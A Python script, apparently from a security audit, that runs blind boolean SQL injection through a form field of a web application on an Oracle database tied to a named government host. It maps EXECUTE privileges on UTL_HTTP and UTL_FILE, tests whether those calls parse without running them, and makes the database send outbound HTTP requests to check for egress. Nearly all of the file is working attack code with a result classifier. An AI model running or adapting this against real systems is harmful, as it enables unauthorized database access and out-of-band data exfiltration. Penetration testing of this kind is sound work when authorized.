"""Решающая батарея по EXECUTE на SYS.UTL_HTTP (F-14).

Что выясняем:

  1. Словарь: видны ли *подпрограммы* SYS.UTL_HTTP (строки с именем аргумента
     появляются только у доступных пакетов) и кому выдан грант EXECUTE.
  2. Различаем «не разбирается» и «не выполняется». Приём: функция ставится в
     ветку `CASE WHEN 1=2 THEN ... END` — разбор и проверка прав происходят
     всегда, а вызова нет. Условие истинно, если вызов допустим.
  3. Контроли: несуществующий пакет (ожидаем ложь) и заведомо доступная
     функция DBMS_UTILITY (ожидаем истину) — показывают, что приём работает.
  4. Сетевой вызов: есть ли у узла БД исходящий доступ и что делает вызов
     к чёрному адресу (таймаут означает, что соединение действительно идёт).

Запуск: python3 tools/grp/exec_ident4.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import log         # noqa: E402

FIO = 'Тест Тест Тест'
OVERHEAD = 8
MAX_PAYLOAD = 100

PROBES = [
    # --- 1. словарь: видны ли подпрограммы SYS.UTL_HTTP --------------------
    ('словарь: строки UTL_HTTP видны',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='UTL_HTTP')"),
    ('словарь: у UTL_HTTP видны строки аргументов',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='UTL_HTTP'"
     " AND G.ARGUMENT_NAME IS NOT NULL)"),
    ('словарь: у UTL_HTTP видна подпрограмма REQUEST',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='UTL_HTTP'"
     " AND G.OBJECT_NAME='REQUEST')"),
    ('словарь: у UTL_HTTP виден аргумент URL',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='UTL_HTTP'"
     " AND G.ARGUMENT_NAME='URL')"),
    ('словарь: у UTL_FILE видны строки аргументов',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='UTL_FILE'"
     " AND G.ARGUMENT_NAME IS NOT NULL)"),
    ('контроль словаря: DBMS_UTILITY видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='DBMS_UTILITY'"
     " AND G.ARGUMENT_NAME IS NOT NULL)"),
    ('контроль словаря: DBMS_SYSTEM не видна',
     "EXISTS(SELECT 1 FROM ALL_ARGUMENTS G WHERE G.PACKAGE_NAME='DBMS_SYSTEM')"),
    # --- 2. объект и синоним -----------------------------------------------
    ('объект UTL_HTTP — пакет',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OBJECT_TYPE='PACKAGE')"),
    ('объект UTL_HTTP — синоним',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OBJECT_TYPE='SYNONYM')"),
    ('владелец пакета UTL_HTTP — SYS',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='SYS')"),
    ('владелец синонима UTL_HTTP — PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS A WHERE A.OBJECT_NAME='UTL_HTTP'"
     " AND A.OWNER='PUBLIC')"),
    ('есть публичный синоним UTL_HTTP',
     "EXISTS(SELECT 1 FROM ALL_SYNONYMS Y WHERE Y.SYNONYM_NAME='UTL_HTTP')"),
    # --- 3. привилегия ------------------------------------------------------
    ('грант EXECUTE на UTL_HTTP',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_HTTP'"
     " AND P.PRIVILEGE='EXECUTE')"),
    ('грант на UTL_HTTP выдан роли PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_HTTP'"
     " AND P.GRANTEE='PUBLIC')"),
    ('грант EXECUTE на UTL_FILE',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='UTL_FILE'"
     " AND P.PRIVILEGE='EXECUTE')"),
    ('грант EXECUTE на DBMS_UTILITY',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_NAME='DBMS_UTILITY'"
     " AND P.PRIVILEGE='EXECUTE')"),
    # --- 4. разбор без выполнения (разрешение имени и права) ---------------
    ('разбор: UTL_HTTP.REQUEST допустим (без вызова)',
     "CASE WHEN 1=2 THEN UTL_HTTP.REQUEST('http://192.0.2.1/') END IS NULL"),
    ('разбор: SYS.UTL_HTTP.REQUEST допустим (без вызова)',
     "CASE WHEN 1=2 THEN SYS.UTL_HTTP.REQUEST('http://192.0.2.1/') END IS NULL"),
    ('контроль разбора: несуществующий пакет (ожидаем ложь)',
     "CASE WHEN 1=2 THEN ZZZ_NO_SUCH_PKG.F() END IS NULL"),
    ('контроль разбора: DBMS_UTILITY.GET_HASH_VALUE (ожидаем истину)',
     "CASE WHEN 1=2 THEN DBMS_UTILITY.GET_HASH_VALUE('a',1,1) END IS NULL"),
    ('контроль разбора: SYS.DBMS_UTILITY.GET_HASH_VALUE (ожидаем истину)',
     "CASE WHEN 1=2 THEN SYS.DBMS_UTILITY.GET_HASH_VALUE('a',1,1) END IS NULL"),
    # --- 5. сеть ------------------------------------------------------------
    ('текст URL доходит целиком (example.com)',
     "LENGTH('http://example.com/')=19"),
    ('текст URL доходит целиком (аудируемый хост)',
     "LENGTH('http://grp.nalog.gov.by/')=24"),
    ('сеть: запрос к example.com, код 200',
     "UTL_HTTP.REQUEST('http://example.com/')=200"),
    ('сеть: запрос к example.com, ответ не пустой',
     "UTL_HTTP.REQUEST('http://example.com/') IS NOT NULL"),
    ('сеть: запрос к аудируемому хосту, код 200',
     "UTL_HTTP.REQUEST('http://grp.nalog.gov.by/')=200"),
    ('сеть: чёрный адрес с таймаутом 5 с (долгая задержка = идёт соединение)',
     "UTL_HTTP.REQUEST('http://198.51.100.1/',NULL,5) IS NOT NULL"),
]


def raw(cond, timeout=180):
    payload = "x'OR(%s)--" % cond
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        return None, 0.0, 'нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=timeout)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:70]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ/ОШИБКА'
    if '//EX[' in text:
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Ветка CASE WHEN 1=2 разбирается и проверяет право на вызов, '
                 'но функцию не выполняет: истина означает, что имя '
                 'разрешается и EXECUTE есть. Ложь и ошибка Oracle приложение '
                 'отдаёт одинаково.'),
        'probes': [],
    }
    out = os.path.join(os.path.dirname(os.path.dirname(
        os.path.dirname(os.path.abspath(__file__)))),
        'data', 'grp', 'exec_ident4.json')

    def save():
        with open(out, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size + OVERHEAD > MAX_PAYLOAD:
            log('%-52s условие не помещается (%d B)' % (title, size))
            state['probes'].append({'probe': title, 'result': 'не помещается'})
            save()
            continue
        text, elapsed, note = raw(cond)
        state['probes'].append({
            'probe': title,
            'result': classify(text),
            'seconds': elapsed,
            'http': note,
        })
        log('%-52s %-11s %6.1f с  %s' % (title, classify(text), elapsed, note))
        save()
    log('записано: %s' % out)


if __name__ == '__main__':
    main()
